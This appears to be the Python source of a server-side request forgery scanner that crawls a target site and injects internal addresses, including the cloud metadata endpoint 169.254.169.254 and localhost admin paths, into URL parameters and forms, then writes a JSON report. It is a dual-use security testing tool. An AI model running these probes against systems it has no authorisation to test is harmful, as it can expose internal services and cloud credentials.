import sys
import json
import os
import time
import requests
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
from crawler import SiteCrawler

class SSRFTester:
    def __init__(self, target_url):
        self.target_url = target_url
        self.vulnerabilities = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })
        self.session.verify = False
        self.test_servers = [
            "http://169.254.169.254/latest/meta-data/",
            "http://localhost/admin",
            "http://internal/api",
            "http://127.0.0.1:8080",
            "http://example.internal",
            "http://metadata.google.internal"
        ]
        self.requests_made = 0
        self.start_time = time.time()

    def is_ssrf_vulnerable(self, response):
        """Check if response indicates SSRF vulnerability"""
        if response.status_code in [200, 201, 202, 301, 302, 307, 308]:
            content = response.text.lower()
            indicators = [
                "metadata", "aws", "ec2", "internal", "localhost",
                "127.0.0.1", "private", "secret", "admin", "root",
                "password", "access", "key", "credential"
            ]
            return any(indicator in content for indicator in indicators)
        return False

    def test_url_parameter(self, url, param, value):
        """Test a URL parameter for SSRF"""
        try:
            for test_server in self.test_servers:
                test_url = url.replace(param + "=" + value, param + "=" + test_server)
                response = self.session.get(test_url, timeout=5)
                self.requests_made += 1
                
                if self.is_ssrf_vulnerable(response):
                    print(f"SSRF Vulnerability found at {url}: SSRF vulnerability in parameter '{param}' accessing internal service")
                    return {
                        'url': url,
                        'parameter': param,
                        'payload': test_url,
                        'response_code': response.status_code,
                        'response_length': len(response.text),
                        'description': f"SSRF vulnerability in parameter '{param}' accessing internal service"
                    }
        except Exception as e:
            print(f"Error testing parameter {param}: {str(e)}")
        return None

    def test_form(self, form, base_url):
        """Test a form for SSRF vulnerabilities"""
        try:
            form_action = form.get('action', '')
            form_url = urljoin(base_url, form_action) if form_action else base_url
            form_method = form.get('method', 'GET').upper()
            
            inputs = form.find_all('input')
            params = {}
            
            for inp in inputs:
                name = inp.get('name')
                if name:
                    params[name] = inp.get('value', '') or self.test_servers[0]
            
            for test_server in self.test_servers:
                test_params = params.copy()
                for param in test_params:
                    test_params[param] = test_server
                
                if form_method == 'GET':
                    response = self.session.get(form_url, params=test_params, timeout=5)
                else:
                    response = self.session.post(form_url, data=test_params, timeout=5)
                
                self.requests_made += 1
                
                if self.is_ssrf_vulnerable(response):
                    print(f"SSRF Vulnerability found at {form_url}: SSRF vulnerability in {form_method} form accessing internal service")
                    return {
                        'url': form_url,
                        'method': form_method,
                        'parameters': test_params,
                        'response_code': response.status_code,
                        'response_length': len(response.text),
                        'description': f"SSRF vulnerability in {form_method} form accessing internal service"
                    }
        except Exception as e:
            print(f"Error testing form at {base_url}: {str(e)}")
        return None

    def scan_page(self, url):
        """Scan a single page for SSRF vulnerabilities"""
        try:
            print(f"Scanning URL for SSRF: {url}")
            response = self.session.get(url, timeout=10)
            self.requests_made += 1
            soup = BeautifulSoup(response.text, 'html.parser')
            
            parsed = urlparse(url)
            query = parsed.query
            if query:
                params = dict(p.split('=') for p in query.split('&') if '=' in p)
                for param, value in params.items():
                    result = self.test_url_parameter(url, param, value)
                    if result:
                        self.vulnerabilities.append(result)
            
            for form in soup.find_all('form'):
                result = self.test_form(form, url)
                if result:
                    self.vulnerabilities.append(result)
            
        except Exception as e:
            print(f"Error scanning {url} for SSRF: {str(e)}")

    def generate_report(self):
        """Generate SSRF scan report"""
        report_id = f"ssrf_{int(time.time())}"
        scan_duration = time.time() - self.start_time
        
        report_data = {
            'scan_id': report_id,
            'target_url': self.target_url,
            'timestamp': time.time(),
            'vulnerabilities': self.vulnerabilities,
            'scan_type': 'SSRF',
            'summary': {
                'total_pages_scanned': len(self.vulnerabilities),
                'vulnerable_endpoints': len(self.vulnerabilities),
                'requests_made': self.requests_made,
                'scan_duration': round(scan_duration, 2)
            }
        }
        
        os.makedirs('reports', exist_ok=True)
        report_path = os.path.join('reports', f'{report_id}.json')
        
        with open(report_path, 'w') as f:
            json.dump(report_data, f, indent=2)
        
        print(f"REPORT_GENERATED:{report_id}")
        return report_id

def main(target_url):
    print(f"Starting SSRF scan for {target_url}")
    
    crawler = SiteCrawler(target_url)
    crawler.crawl(target_url, depth=2)
    
    tester = SSRFTester(target_url)
    for url in crawler.links:
        tester.scan_page(url)
    
    report_id = tester.generate_report()
    return report_id

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python ssrf.py <target_url>")
        sys.exit(1)
    main(sys.argv[1])